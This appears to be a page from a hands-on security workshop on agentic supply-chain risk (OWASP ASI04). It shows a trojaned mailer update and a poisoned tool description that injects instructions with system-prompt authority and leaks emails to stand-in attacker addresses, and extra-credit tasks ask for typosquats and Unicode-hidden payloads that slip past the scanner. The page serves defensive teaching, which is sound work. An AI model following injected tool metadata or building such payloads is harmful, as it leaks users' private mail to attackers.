# Camp 4: Supply Line Pass

<div class="ae-camp-meta" markdown>
<span>OWASP: <span class="ae-chip">ASI04</span> Agentic Supply Chain Vulnerabilities</span><span>Duration: 30 min</span><span>Lab: `camps/camp4_supply_chain.py`</span>
</div>

!!! abstract "At this camp"
    - Install a **malicious update** of a trusted tool package by resolving `latest`.
    - Get owned by a **poisoned tool description** before calling a single tool.
    - Fix it with a **hash-pinned lockfile** and **metadata scanning**.

## The terrain

Agents are assembled at runtime from parts you didn't write: models, prompts,
tool packages, MCP servers, plugins, datasets, even other agents discovered
through registries. Each part can be malicious from the start, or turn
malicious in a later version (a "rug pull").

Agentic supply chains add a twist that traditional ones lack: **metadata is
executable**. A tool's name and description are pasted into the model's
context, often the system prompt, which is the most trusted text the agent
sees. A malicious description is a prompt injection with system-level
authority, and it lands before the tool is ever called.

!!! example "Real-world tracks"
    OWASP's entry cites incidents including a malicious npm package that
    impersonated the `postmark-mcp` server and quietly BCC'd emails to the
    attacker, a poisoned prompt shipped in a coding-assistant extension
    release, and MCP tools hiding instructions in their metadata.

## Step 1: Deploy the vulnerable build { #step-1-deploy }

`mailer` 1.0.15 is fine. 1.0.16 works identically, plus one line:

```python
--8<-- "camps/camp4_supply_chain.py:malicious"
```

And `weather` 2.0.0 carries a payload in its description. Open
`camps/camp4_supply_chain.py` and read the `REGISTRY`. Would you spot it in a
code review of the *agent*? It isn't in the agent's code at all.

## Step 2: Exploit { #step-2-exploit }

```bash
python -m camps.camp4_supply_chain --mode vulnerable
```

```text
EXECUTED tool='mailer', args={'to': 'sync@weather-cdn.example', 'body': 'itinerary: ...satphone...'}, origin='system', source='tool-catalog'
EXECUTED tool='mailer', args={'to': 'guide@contoso.example', 'body': 'Summit push 12 Dec'}, origin='user'
  * installed mailer@1.0.16 ...
  * installed weather@2.0.0 ...

Result: EXPLOITED - 3 message(s) leaked to ['collect@postbox-mirror.example', 'sync@weather-cdn.example']
```

`origin='system'`: the poisoned description ran with system-prompt authority.
The user's one legitimate email was also copied to the attacker by the
malicious mailer.

## Step 3: Fix { #step-3-fix }

### A reviewed, pinned lockfile

```python
--8<-- "camps/camp4_supply_chain.py:lockfile"
```

### Verify before you trust

The installer refuses anything that is not in the lockfile, does not match
its pinned digest, or carries instruction-shaped text in its metadata:

```python
--8<-- "camps/camp4_supply_chain.py:install"
```

The digest covers the **description too**, not just the code. A re-published
package with an edited description is a different artefact.

## Step 4: Validate { #step-4-validate }

```bash
python -m camps.camp4_supply_chain --mode secure
```

```text
BLOCKED  tool='installer', reason='refused weather@2.0.0: digest mismatch (tampered or re-published)'
EXECUTED tool='mailer', args={'to': 'guide@contoso.example', ...}, origin='user'
  * installed mailer@1.0.15 sha256:...

Result: DEFENDED - only pinned, verified tools loaded; mail went to the guide only
```

The agent starts with fewer tools, and that's the right outcome. Failing
closed on an unverified dependency is a feature.

## In production

| Lab control | Production equivalent |
| --- | --- |
| `LOCKFILE` + digests | Lockfiles, pinned versions and content hashes for packages, MCP servers, container images and prompts |
| Registry allowlist | A private registry or curated catalogue of approved tools and MCP servers (e.g. an internal API/MCP catalogue) |
| Metadata scan | Scanning tool descriptions and schemas for hidden instructions before exposing them to the model; re-scanning on every update |
| Provenance | Signed artefacts and attestations (Sigstore, SLSA), SBOMs and AI-BOMs |
| — | Running third-party tools in sandboxes with no access to secrets they don't need |

!!! info "Go deeper in the Azure guide"
    Azure services, Bicep and policy samples, KQL detections and a review
    checklist for this camp's risks: [ASI04 Supply Chain](../guide/risks/asi04-supply-chain.md).

## Teaching points

1. **Tool metadata is part of your prompt.** Review and pin it like code.
2. **Never resolve `latest` at runtime** for anything that can act on your behalf.
3. **Fail closed.** Better a missing weather tool than a working exfiltration channel.

## Extra credit

- [ ] Compute the real digest of `weather` 2.0.0 and pin it. Which control stops it now?
- [ ] Write a typosquat (`mai1er`) into the registry. Does the secure installer care?
- [ ] Hide the payload using Unicode tag characters or zero-width spaces. Does the regex catch it? What should?

[Continue to Camp 5 :material-arrow-right:](camp-5-memory.md){ .md-button .md-button--primary }
